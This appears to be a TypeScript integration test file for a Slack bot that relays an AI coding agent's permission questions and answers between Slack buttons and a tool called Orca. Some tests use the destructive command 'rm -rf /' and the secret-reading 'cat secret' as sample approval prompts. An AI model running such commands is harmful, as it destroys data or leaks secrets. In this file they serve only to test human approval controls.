  await until('hidden', () => /Answer it in Orca/.test(slack.read(card)))
  slack.channels.delete(CHANNEL)
  await until('back', () => /git push.*didn't get through/s.test(slack.read(card)))
  assert.equal(slack.buttons(card).length, 2)
  // A new one waits as well.
  slack.channels.set(CHANNEL, { is_ext_shared: true })
  await orca.events({ ...pane, kind: 'prompt', prompt: approval('p1', 'cat secret') })
  await until('hidden', () => slack.buttons(card).length === 0)
  assert.equal(live(), undefined)
  slack.channels.delete(CHANNEL)
  await until('asked', () => live() !== undefined && /cat secret/.test(slack.read(live()!)))
})

test('an owner put out of the channel answers nothing there', async (t) => {
  const { slack, ask, handled, sent } = await running(t)
  const press = slack.press(await ask(), 'Allow once')
  slack.members = slack.members.filter((each) => each !== 'U0OWNER')
  await slack.deliver(press, 'interactive')
  await handled(1)
  assert.deepEqual(sent(), [])
})

test('a press handled while Slack was asked about it is not handled again', async (t) => {
  const { slack, server, ask, handled, sent, settle } = await running(t)
  const card = await ask()
  slack.meanwhile('users.info', () => void server.store.run('UPDATE slack_presses SET handled = 1'))
  await slack.click(card, 'Allow once')
  await handled(1)
  await settle()
  assert.deepEqual(sent(), [])
})

test('an answer Orca took and never spoke of again is shown as unclear', async (t) => {
  const { slack, orca, next, server, ask } = await running(t)
  const card = await ask()
  await slack.click(card, 'Allow once')
  const answer = await next()
  await orca.ack(received(answer))
  await until('sending', () => /Passing it on/.test(slack.read(card)))
  server.clock.ahead += 7 * 60_000
  await orca.poll()
  await until('unclear', () => /isn't clear.*Check in Orca/.test(slack.read(card)))
  assert.deepEqual(slack.buttons(card), [])
  await orca.ack(done(answer))
  await until('answered', () => /chosen by <@U0OWNER>\.$/.test(slack.read(card)))
})

test('presses of others are not kept, and do not hold up the owner', async (t) => {
  const { slack, server, ask, find, next } = await running(t)
  await ask()
  const others = Array.from({ length: 60 }, (_, index) => slack.press(find(/Working/)!, 'Stop', `U0X${index}`))
  await Promise.all(others.map((each) => slack.deliver(each, 'interactive')))
  await slack.click(find(/Working/)!, 'Stop')
  assert.equal((await next()).kind, 'cancel')
  assert.equal(server.store.all('SELECT 1 FROM slack_presses').length, 1)
})

test('a press on a card whose post Slack never confirmed waits until it is known', async (t) => {
  const { slack, orca, pane, find, next } = await running(t, { bot: { landMs: 400 } })
  slack.failNext('chat.postMessage', { after: true, hang: true })
  await orca.events({ ...pane, kind: 'prompt', prompt: approval() })
  await until('landed', () => find(/permission/) !== undefined)
  await slack.click(find(/permission/)!, 'Allow once')
  assert.equal((await next()).optionId, 'once')
  assert.equal(slack.messages.filter((each) => each.blocks && /permission/.test(slack.read(each))).length, 1)
  assert.deepEqual(slack.ephemeral, [])
})

test('a card found again after its post was lost is brought up to date', async (t) => {
  const { slack, orca, pane, find } = await running(t, { bot: { landMs: 200 } })
  slack.failNext('chat.postMessage', { after: true, hang: true })
  await orca.events({ ...pane, kind: 'prompt', prompt: approval() })
  await until('landed', () => find(/permission/) !== undefined)
  await orca.events({ ...pane, kind: 'prompt', prompt: approval(), answered: true })
  await until('up to date', () => /This question is closed/.test(slack.read(find(/permission/)!)))
})

test('buttons go in the end though Slack turned the change down at first', async (t) => {
  const { slack, orca, pane, ask } = await running(t)
  const card = await ask()
  slack.failNext('chat.update', { error: 'external_channel_migrating' }, { status: 429, error: 'ratelimited', retryAfter: 1 })
  await orca.events({ ...pane, kind: 'prompt', prompt: approval(), answered: true })
  await until('closed', () => /This question is closed/.test(slack.read(card)))
  assert.deepEqual(slack.buttons(card), [])
})

test('"Working on it" appears though Slack took no more posts at first', async (t) => {
  const { slack, orca, next } = await startSlack(t)
  slack.failNext('chat.postMessage', { status: 429, error: 'ratelimited', retryAfter: 1 })
  await slack.say('U0OWNER', `${AT} go`)
  await orca.accept(await next())
  await until('working', () => slack.posts().some((text) => /Working/.test(text)))
  assert.equal(slack.posts().length, 1)
})

test("a chat's late word on its question does not close the same one of the next chat", async (t) => {
  const { slack, orca, next, pane, ask, live } = await running(t)
  const card = await ask()
  await slack.click(card, 'Allow once')
  const answer = await next()
  await orca.ack(received(answer))
  await orca.events({ ...pane, kind: 'unlinked' })
  await orca.events(
    { ...pane, paneKey: 'chat:2', kind: 'turn-started', at: TURN + 50 },
    { ...pane, paneKey: 'chat:2', kind: 'prompt', prompt: approval('p1', 'rm -rf /') }
  )
  await orca.ack(done(answer))
  await until('answered', () => /git push.*Allow once, chosen by/s.test(slack.read(card)))
  await until('asked', () => live() !== undefined)
  assert.match(slack.read(live()!), /rm -rf/)
})

for (const [name, result] of [
  ['refused', { outcome: 'refused', reason: 'prompt_not_pending' }],
  ['accepted', { outcome: 'accepted' }]
] as const) {
  test(`an answer to the words before, ${name} late, leaves the new question and its answer alone`, async (t) => {
    const { slack, orca, next, pane, ask, live, sent } = await running(t)
    await slack.click(await ask(), 'Allow once')
    const first = await next()
    await orca.events({ ...pane, kind: 'prompt', prompt: approval('p1', 'rm -rf /') })
    await until('asked anew', () => live() !== undefined && /rm -rf/.test(slack.read(live()!)))
    const card = live()!
    await slack.click(card, 'Reject')
    await until('queued', () => sent().at(-1) === 'answer queued')
    await orca.ack(done(first, result))
    assert.deepEqual((await orca.deliveries()).map(({ optionId }) => optionId), ['reject'])
    await until('passed on', () => /Reject, chosen by/.test(slack.read(card)))
  })
}

test("a snapshot of another chat takes back what waits for the one before, and asks its question itself", async (t) => {
  const { slack, orca, next, pane, ask, live, sent } = await running(t)
  const card = await ask()
  await slack.click(card, 'Allow once')
  await until('queued', () => sent().length === 1)
  await orca.hello()
  const entry = { ...pane, paneKey: 'chat:2', agent: 'claude', working: false, turnId: TURN + 50, prompt: approval() }
  await orca.events({ kind: 'snapshot', conversations: [entry] })
  assert.deepEqual([sent(), await orca.deliveries()], [['answer blocked'], []])
  await until('asked again', () => live() !== undefined)
  assert.notEqual(live()!.ts, card.ts)
  assert.match(slack.read(card), /closed/)
  await slack.click(live()!, 'Reject')
  assert.equal((await next()).optionId, 'reject')
})

test('a chat that takes a thread over without a word has questions of its own, though in the same words', async (t) => {
  const { slack, orca, pane, ask, live, sent, settle } = await running(t)
  const card = await ask()
  await slack.click(card, 'Allow once')
  await until('queued', () => sent().length === 1)
  const other = { ...pane, paneKey: 'chat:2' }
  await orca.events({ ...other, kind: 'turn-started', at: TURN + 50 })
  assert.deepEqual(sent(), ['answer blocked'])
  await orca.events({ ...other, kind: 'prompt', prompt: approval() })
  await until('asked', () => live() !== undefined && live()!.ts !== card.ts)
  // What is still to come from the chat before is about its own.
  await orca.events({ ...pane, kind: 'prompt', prompt: approval(), answered: true })
  await settle()
  assert.notEqual(live(), undefined)
})

test('the same question in the next turn is asked again, and news of the one before is not', async (t) => {
  const { slack, orca, next, pane, ask, live, settle } = await running(t)
  const card = await ask()
  await slack.click(card, 'Allow once')
  await orca.accept(await next())
  await orca.events({ ...pane, kind: 'prompt', prompt: approval() })
  await settle()
  assert.equal(live(), undefined)
  await orca.events(
    { ...pane, kind: 'turn-ended', turnId: TURN, at: TURN + 1, stopReason: null, stateOnly: true },
    { ...pane, kind: 'turn-started', at: TURN + 50 },
    { ...pane, kind: 'prompt', prompt: approval() }
  )
  await until('asked again', () => live() !== undefined)
  assert.notEqual(live()!.ts, card.ts)
  assert.match(slack.read(card), /Allow once, chosen by/)
  await slack.click(live()!, 'Reject')
  assert.equal((await next()).optionId, 'reject')
})

test('a stop does not reach the turn of another chat that began in the same millisecond', async (t) => {
  const { slack, orca, find, pane, handled, sent } = await running(t)
  const press = slack.press(find(/Working/)!, 'Stop')
  await orca.events({
    kind: 'snapshot',
    conversations: [{ ...pane, paneKey: 'chat:2', agent: 'claude', working: true, turnId: TURN, prompt: null }]
  })
  await slack.deliver(press, 'interactive')
  await handled(1)
  assert.deepEqual(sent(), [])
})

test('a stop does not wait behind presses on a card nobody can place yet', async (t) => {
  const { slack, orca, pane, find, next, server } = await running(t)
  slack.failNext('chat.postMessage', { after: true, hang: true })
  slack.failNext('conversations.replies', { status: 429, error: 'ratelimited', retryAfter: 30 })
  await orca.events({ ...pane, kind: 'prompt', prompt: approval() })
  await until('landed', () => find(/permission/) !== undefined)
  const { actions, container } = slack.press(find(/permission/)!, 'Allow once')
  for (let count = 0; count < 60; count++) {
    new SlackStore(server.store).receivePress('bot-1', {
      channel: container.channel_id,
      messageTs: container.message_ts,
      actionTs: `${(Date.now() / 1000).toFixed(3)}${100 + count}`,
      userId: 'U0OWNER',
      threadTs: null,
      action: 'answer',
      value: actions[0]!.value
    }, server.now() - 1_000)
  }
  await slack.click(find(/Working/)!, 'Stop')
  assert.equal((await next()).kind, 'cancel')
})

// --- Questions the agent doesn't wait for: Orca v1.4.322 and on ---

const aside = (promptId = 'a1', more: object = {}) => ({
  kind: 'question',
  promptId,
  question: 'Which database?',
  options: [
    { id: '1', label: 'Test' },
    { id: '2', label: 'Live' }
  ],
  byReply: true,
  outlivesTurn: true,
  ...more
})

test('a question that outlives its turn keeps its buttons, and its answer is a request of its own', async (t) => {
  const { slack, orca, next, pane, ask, ended, live, find, sent, settle, start } = await running(t)
  const card = await ask(aside())
  assert.match(slack.read(card), /Which database\?/)
  await ended('quiet')
  // Orca tells it again once its turn is over.
  await orca.events({ ...pane, kind: 'prompt', prompt: aside() })
  await until('at rest', () => find(/Working/) === undefined)
  await settle()
  assert.equal(live()?.ts, card.ts)
  assert.equal(slack.messages.filter((each) => each.blocks).length, 1)

  await slack.click(card, 'Test')
  const answer = await next()
  assert.deepEqual([answer.kind, answer.promptId, answer.optionId], ['answer', 'a1', '1'])
  // Orca makes a message of it, and names its author to the agent by this.
  const { asker, askedAt } = answer as unknown as { asker: Record<string, unknown>; askedAt: number }
  assert.deepEqual(asker, {
    userId: 'U0OWNER',
    role: 'owner',
    place: { kind: 'channel', id: CHANNEL },
    text: 'Test',
    context: []
  })
  assert.ok(Math.abs(askedAt - Date.now()) < 60_000)
  await orca.accept(answer)
  await until('answered', () => /Test, chosen by <@U0OWNER>\.$/.test(slack.read(card)))
  await orca.events({ ...pane, kind: 'turn-started', at: TURN + 50, deliveryId: answer.deliveryId })
  await until('can be stopped', () => slack.buttons(find(/Working/)).length === 1)
  await until('eyes', () => slack.reactionsOn(card).includes('eyes'))
  await slack.click(find(/Working/)!, 'Stop')
  assert.equal((await next()).turnId, TURN + 50)
  await orca.events(
    { ...pane, kind: 'turn-ended', turnId: TURN + 50, at: TURN + 60, stopReason: null, stateOnly: true },
    {
      kind: 'reply',
      conversation: start.conversation,
      deliveryIds: [answer.deliveryId],
      answerDeliveryId: answer.deliveryId,
      outcome: 'answered',
      prose: 'The test one, then.',
      turnId: TURN + 50
    }
  )
  await until('posted', () => slack.posts().includes('The test one, then.'))
  await until('done', () => find(/Working|Stopping/) === undefined && slack.reactionsOn(card).includes('white_check_mark'))
  assert.equal(sent().length, 2)
})

test('a snapshot that shows what the agent waits for says nothing of a question it does not wait for', async (t) => {
  const { slack, orca, pane, ask, ended, sent, settle } = await running(t)
  const card = await ask(aside())
  await ended('quiet')
  await slack.click(card, 'Test')
  await until('queued', () => sent().length === 1)
  await orca.hello()
  const entry = { ...pane, agent: 'codex', working: false, turnId: TURN + 50 }
  await orca.events({ kind: 'snapshot', conversations: [{ ...entry, prompt: approval() }] })
  assert.deepEqual((await orca.deliveries()).map(({ promptId }) => promptId), ['a1'])
  await settle()
  assert.match(slack.read(card), /Passing it on/)
})

test('the time of an answer is when its button was pressed', async (t) => {
  const { slack, next, ask } = await running(t)
  const press = slack.press(await ask(aside()), 'Test')
  const pressedAt = Date.now() - 40_000
  const action = { ...press.actions[0], action_ts: `${(pressedAt / 1000).toFixed(3)}000` }
  await slack.deliver({ ...press, actions: [action] }, 'interactive')
  assert.equal((await next()).askedAt, pressedAt)
})

test('without room for buttons the card still says that words answer', async (t) => {
  const options = [{ id: '1', label: 'x', description: 'y'.repeat(600) }, { id: '2', label: 'z' }]
  const { slack, orca, pane, ask, find } = await running(t)
  const card = await ask(aside('a1', { options }))
  assert.match(slack.read(card), /too long to show here/)
  assert.match(JSON.stringify(card.blocks), /The next message to the bot here answers it too/)
  await orca.events({ ...pane, kind: 'prompt', prompt: aside('b1', { options, outlivesTurn: undefined, question: 'And?' }) })
  const all = () => slack.messages.filter((each) => each.blocks && /too long/.test(slack.read(each)))
  await until('asked', () => all().length === 2)
  assert.doesNotMatch(JSON.stringify(all()[1]!.blocks), /answers it too/)
  assert.ok(find(/Working/))
})

test('a question that outlives its turn is the same one in the turns after', async (t) => {
  const { slack, orca, pane, ask, ended, live, settle } = await running(t)
  const card = await ask(aside())
  await ended('quiet')
  // Not a person's message but, say, a worker's report started this one.
  await orca.events(
    { ...pane, kind: 'turn-started', at: TURN + 50 },
    { ...pane, kind: 'prompt', prompt: aside() }
  )
  await settle()
  assert.equal(live()?.ts, card.ts)
  assert.equal(slack.messages.filter((each) => /has a question/.test(each.text)).length, 1)
})

test('an answer the turn waited for is no request of its own', async (t) => {
  const { slack, orca, next, ask, ended, find, settle } = await running(t)
  const card = await ask()
  await slack.click(card, 'Allow once')
  await orca.accept(await next())
  await ended('quiet')
  await until('over', () => find(/Working/) === undefined)
  await settle()
  assert.deepEqual([find(/Working/), slack.reactionsOn(card)], [undefined, []])
})

test('an answer that waits stays when its turn ends and another starts, if its question does', async (t) => {
  const { slack, orca, pane, ask, ended, sent } = await running(t)
  await slack.click(await ask(aside()), 'Test')
  await until('queued', () => sent().length === 1)
  await ended('quiet')
  await orca.events({ ...pane, kind: 'turn-started', at: TURN + 50 })
  assert.deepEqual((await orca.deliveries()).map(({ optionId }) => optionId), ['1'])
})

test('a question the agent does not wait for is over when Orca says so, or asks another', async (t) => {
  const { slack, orca, pane, ask, ended, live, find } = await running(t)
  const first = await ask(aside())
  await ended('quiet')
  await orca.events({ ...pane, kind: 'prompt', prompt: aside('a2', { question: 'Which region?' }) })
  await until('the next', () => live() !== undefined && /region/.test(slack.read(live()!)))
  await until('closed', () => /This question is closed/.test(slack.read(first)))
  // By words, by Skip, or cleared: Orca doesn't say which.
  const second = live()!
  await orca.events({ ...pane, kind: 'prompt', prompt: aside('a2', { question: 'Which region?' }), answered: true })
  await until('closed', () => slack.buttons(second).length === 0)
  assert.match(slack.read(second), /This question is closed\.$/)
  assert.doesNotMatch(slack.read(second), /[Aa]nswered/)

  await orca.events({ ...pane, kind: 'prompt', prompt: aside('a3') })
  await until('third', () => live() !== undefined)
  const third = live()!
  const entry = { ...pane, agent: 'codex', working: false, turnId: TURN + 90 }
  await orca.hello()
  await orca.events({ kind: 'snapshot', conversations: [{ ...entry, prompt: aside('a3') }] })
  assert.equal(live()?.ts, third.ts)
  assert.equal(find(/Working/), undefined)
  await orca.events({ kind: 'snapshot', conversations: [{ ...entry, prompt: null }] })
  await until('closed', () => live() === undefined)
  assert.equal(slack.messages.filter((each) => each.blocks).length, 3)
})

test('a snapshot with a question at rest names no turn that could be stopped', async (t) => {
  const { orca, pane, server, start } = await running(t)
  const { externalId } = start.conversation
  await orca.events({
    kind: 'snapshot',
    conversations: [{ ...pane, agent: 'codex', working: false, turnId: TURN, prompt: aside() }]
  })
  assert.throws(() => server.store.cancel(externalId, 'U0OWNER', server.now()), /no turn is running/)
})

test('the card says that words answer only where Orca takes them for an answer', async (t) => {
  const { slack, ask, orca, pane, live } = await running(t)
  const hint = (card: Message) => JSON.stringify((card.blocks as object[]).at(-1))
  const card = await ask(aside())
  assert.match(hint(card), /next message to the bot here answers it too/)
  for (const [index, prompt] of [aside('b1', { outlivesTurn: undefined }), approval('b2')].entries()) {
    await orca.events({ ...pane, kind: 'prompt', prompt })
    const all = () => slack.messages.filter((each) => slack.buttons(each).length === 2)
    await until('asked', () => all().length === index + 2)
    assert.match(hint(all().at(-1)!), /A message here is not an answer/)
  }
  assert.ok(live())
})

test('in the direct messages of someone else such a question is shown, for them to answer in words', async (t) => {
  const { slack, orca, next } = await startSlack(t, { members: ['U0MEMBER'] })
  await slack.say('U0MEMBER', 'hello', { channel: 'D0MEMBER', channel_type: 'im' })
  const start = await next()
  await orca.accept(start)
  await orca.events({ conversation: start.conversation, paneKey: 'c', kind: 'prompt', prompt: aside() })
  const card = () => slack.messages.find(({ text }) => /has a question/.test(text))
  await until('asked', () => card() !== undefined)
  assert.match(slack.read(card()!), /Which database\?1\. Test2\. Live/)
  assert.deepEqual(slack.buttons(card()), [])
  assert.match(JSON.stringify(card()!.blocks), /next message here answers it/)
})

test('a question left from an earlier turn is over once the next one starts', async (t) => {
  const { slack, orca, pane, ask, ended } = await running(t)
  const card = await ask()
  // The end of the first comes late, and Orca says nothing else of its question.
  await orca.events({ ...pane, kind: 'turn-started', at: TURN + 50 })
  await ended('interrupted')
  await until('closed', () => /This question is closed/.test(slack.read(card)))
})

test('a question open when Orca restarts is one to answer there, and the answer still comes', async (t) => {
  const { slack, orca, pane, start, asked, ask, find, server, settle } = await running(t)
  const card = await ask()
  // As v1.4.322 does it: it knows of no turn and no question, and says nothing of them until all is over.
  await orca.hello()
  await orca.events({ kind: 'snapshot', conversations: [{ ...pane, agent: 'claude', working: false, prompt: null }] })
  await until('unknown', () => /The agent may still wait for an answer\. Check in Orca\.$/.test(slack.read(card)))
  await until('no Stop', () => slack.buttons(find(/Working/)).length === 0)
  assert.deepEqual(slack.buttons(card), [])
  // Nor is it called closed when "Working on it" is given up, for the agent waits on.
  new SlackStore(server.store).endLost(server.now() + 16 * 60_000)
  await until('given up', () => find(/Working/) === undefined)
  await settle()
  assert.match(slack.read(card), /may still wait/)
  await orca.events(
    {
      kind: 'reply',
      conversation: start.conversation,
      deliveryIds: [start.deliveryId],
      answerDeliveryId: start.deliveryId,
      outcome: 'answered',
      prose: 'pushed',
      turnId: TURN + 7
    },
    { ...pane, kind: 'turn-ended', turnId: TURN + 7, at: TURN + 9, stopReason: 'success', stateOnly: true }
  )
  await until('posted', () => slack.posts(asked.ts).includes('pushed'))
  await until('closed', () => /This question is closed\.$/.test(slack.read(card)))
})

test('a question asked again after Orca restarted, with other option ids, leaves no card of before waiting', async (t) => {
  const { slack, orca, next, pane, ask, live } = await running(t)
  const card = await ask()
  await orca.hello()
  await orca.events({ kind: 'snapshot', conversations: [{ ...pane, agent: 'claude', working: false, prompt: null }] })
  await until('unknown', () => /may still wait/.test(slack.read(card)))
  const anew = options.map((option) => ({ ...option, id: `new-${option.id}` }))
  await orca.events({ ...pane, kind: 'prompt', prompt: approval('p1', 'git push', { options: anew }) })
  await until('asked again', () => live() !== undefined)
  assert.notEqual(live()!.ts, card.ts)
  await until('closed', () => /This question is closed\.$/.test(slack.read(card)))
  await slack.click(live()!, 'Allow once')
  assert.equal((await next()).optionId, 'new-once')
})

test("Orca's option ids reach neither Slack nor the log", async (t) => {
  const { slack, orca, next, pane, start, ask, server } = await running(t)
  const secret = options.map((option) => ({ ...option, id: `hidden-${option.id}` }))
  const card = await ask(approval('p1', 'git push', { options: secret }))
  await slack.click(card, 'Allow once')
  const answer = await next()
  assert.equal(answer.optionId, 'hidden-once')
  await orca.ack(done(answer, { outcome: 'refused', reason: 'agent_not_reachable' }))
  await until('back', () => /didn't get through/.test(slack.read(card)))
  // One without a name can only be chosen at the command line.
  const nameless = [...secret, { id: 'hidden-nameless', label: '' }]
  await orca.events({ ...pane, kind: 'prompt', prompt: approval('p2', 'git pull', { options: nameless }) })
  const second = () => slack.messages.find((each) => each.blocks && /git pull/.test(slack.read(each)))
  await until('second', () => second() !== undefined)
  const conversation = start.conversation.externalId
  server.store.answer({ conversation, userId: 'U0OWNER', optionId: 'hidden-nameless' }, server.now())
  await until('sending', () => /chosen by/.test(slack.read(second()!)))
  assert.doesNotMatch(JSON.stringify([slack.calls, slack.messages, slack.ephemeral, server.logs]), /hidden-/)
})

test('a button shown by the version before chooses nothing, and its card is drawn anew', async (t) => {
  const { slack, next, ask, stopBot, startBot, handled, sent, server } = await running(t)
  const card = await ask({
    kind: 'question',
    promptId: 'q1',
    question: 'Which?',
    options: [{ id: '1', label: 'Test' }, { id: '2', label: 'Production' }, { id: '0', label: 'None' }]
  })
  const drawn = slack.buttons(card).map(({ value }) => value)
  await stopBot()
  // That version put Orca's ids there.
  slack.buttons(card).forEach((button, index) => (button.value = ['1', '2', '0'][index]!))
  server.store.run(`UPDATE prompts SET shown = 'before'`)
  const old = slack.press(card, 'Test')
  await startBot()
  await slack.deliver(old, 'interactive')
  await handled(1)
  await until('drawn anew', () => slack.buttons(card).every(({ value }, index) => value === drawn[index]))
  assert.deepEqual(sent(), [])
  await until('told', () => /Press again/.test(slack.ephemeral.at(-1)?.text ?? ''))
  await slack.click(card, 'Test')
  assert.equal((await next()).optionId, '1')
})

test('a question answered in Orca while this server was away is closed for certain once Orca says how it went on', async (t) => {
  for (const working of [true, false]) {
    const { slack, orca, pane, ask, ended } = await running(t)
    const card = await ask()
    await orca.hello()
    const turn = working ? { turnId: TURN } : {}
    await orca.events({ kind: 'snapshot', conversations: [{ ...pane, agent: 'claude', working, prompt: null, ...turn }] })
    if (!working) {
      await until('unknown', () => /Check in Orca/.test(slack.read(card)))
      await ended('quiet')
    }
    await until('closed', () => /This question is closed\.$/.test(slack.read(card)))
  }
})

test('a question of a deleted chat is closed, also when what the thread asked for was given up before', async (t) => {
  const { slack, orca, pane, ask, find, server } = await running(t)
  const card = await ask()
  await orca.hello()
  await orca.events({ kind: 'snapshot', conversations: [{ ...pane, agent: 'claude', working: false, prompt: null }] })
  await until('unknown', () => /may still wait/.test(slack.read(card)))
  new SlackStore(server.store).endLost(server.now() + 16 * 60_000)
  await until('given up', () => find(/Working/) === undefined)
  await orca.events({ ...pane, kind: 'unlinked' })
  await until('closed', () => /This question is closed\.$/.test(slack.read(card)))
})

// Orca leaves out chats that rested for a week, also one whose question it didn't read in time.
test('a chat missing from a snapshot keeps its buttons, and its answer goes out', async (t) => {
  const { slack, orca, next, ask, ended, sent, settle } = await running(t)
  const card = await ask(aside())
  await ended('quiet')
  await orca.hello()
  await settle()
  assert.equal(slack.buttons(card).length, 2)
  await slack.click(card, 'Test')
  await until('queued', () => sent().length === 1)
  await orca.hello()
  await settle()
  assert.match(slack.read(card), /Passing it on/)
  assert.equal((await next()).optionId, '1')
})

// Its thread has no chat in Orca any more; the chat is gone but not yet its thread; or Orca finds no question.
for (const reason of ['external_conversation_not_found', 'chat_gone', 'prompt_not_pending']) {
  test(`a button left of a chat deleted while this server was away closes its question: ${reason}`, async (t) => {
    const { slack, orca, next, asked, ask, ended, find, settle } = await running(t)
    const atRest = reason !== 'external_conversation_not_found'
    const card = await ask(atRest ? aside() : approval())
    if (atRest) {
      await ended('quiet')
    }
    await orca.hello()
    await slack.click(card, atRest ? 'Test' : 'Allow once')
    const answer = await next()
    await orca.ack(received(answer), done(answer, { outcome: 'refused', reason }))
    await until('closed', () => /This question is closed\.$/.test(slack.read(card)))
    await until('over', () => find(/Working/) === undefined)
    await settle()
    assert.deepEqual([slack.buttons(card), find(/Working/)], [[], undefined])
    await slack.say('U0OWNER', 'again', { thread_ts: asked.ts })
    assert.equal((await next()).kind, reason === 'prompt_not_pending' ? 'send' : 'start')
  })
}

test('a refusal of an answer for the chat before leaves the next one alone', async (t) => {
  const { slack, orca, next, pane, ask, find, live, server } = await running(t)
  await slack.click(await ask(), 'Allow once')
  const answer = await next()
  await orca.ack(received(answer))
  const other = { ...pane, paneKey: 'chat:2' }
  await orca.events({ ...other, kind: 'turn-started', at: TURN + 50 }, { ...other, kind: 'prompt', prompt: approval('p2') })
  await orca.ack(done(answer, { outcome: 'refused', reason: 'external_conversation_not_found' }))
  await until('asked', () => live() !== undefined)
  assert.equal(server.store.get('SELECT has_chat FROM conversations')?.has_chat, 1)
  assert.equal(slack.buttons(find(/Working/)).length, 1)
})

test('an answer whose chat is deleted before Orca says it was taken leaves no "Working on it"', async (t) => {
  for (const next of [[], [{ kind: 'linked', agent: 'claude' }]]) {
    const { slack, orca, pane, ask, ended, find, next: delivery, settle } = await running(t)
    const card = await ask(aside())
    await ended('quiet')
    await until('at rest', () => find(/Working/) === undefined)
    await slack.click(card, 'Test')
    const answer = await delivery()
    await orca.ack(received(answer))
    await orca.events({ ...pane, kind: 'unlinked' }, ...next.map((event) => ({ ...pane, paneKey: 'chat:2', ...event })))
    await orca.ack(done(answer))
    await until('answered', () => /Test, chosen by <@U0OWNER>\.$/.test(slack.read(card)))
    await settle()
    assert.deepEqual([find(/Working/), slack.reactionsOn(card)], [undefined, []])
  }
})

test('a message whose chat is deleted before Orca says it was taken leaves no "Working on it"', async (t) => {
  const { slack, orca, pane, asked, ended, find, next, settle } = await running(t)
  await ended('quiet')
  await slack.say('U0OWNER', 'more', { thread_ts: asked.ts })
  const send = await next()
  await orca.ack(received(send))
  await orca.events({ ...pane, kind: 'unlinked' })
  await orca.ack(done(send))
  await until('over', () => find(/Working/) === undefined)
  await settle()
  assert.equal(find(/Working/), undefined)
})

test('a message that was answered stays so when its chat is deleted before Orca says it was taken', async (t) => {
  const { slack, orca, pane, asked, ended, next, settle } = await running(t)
  await ended('quiet')
  const more = await slack.say('U0OWNER', 'more', { thread_ts: asked.ts })
  const send = await next()
  await orca.ack(received(send))
  await orca.events(
    {
      kind: 'reply',
      conversation: send.conversation,
      deliveryIds: [send.deliveryId],
      answerDeliveryId: send.deliveryId,
      outcome: 'answered',
      prose: 'here',
      turnId: TURN + 50
    },
    { ...pane, kind: 'unlinked' }
  )
  await until('done', () => slack.reactionsOn(more).includes('white_check_mark'))
  await orca.ack(done(send))
  await settle()
  assert.deepEqual(slack.reactionsOn(more), ['white_check_mark'])
})
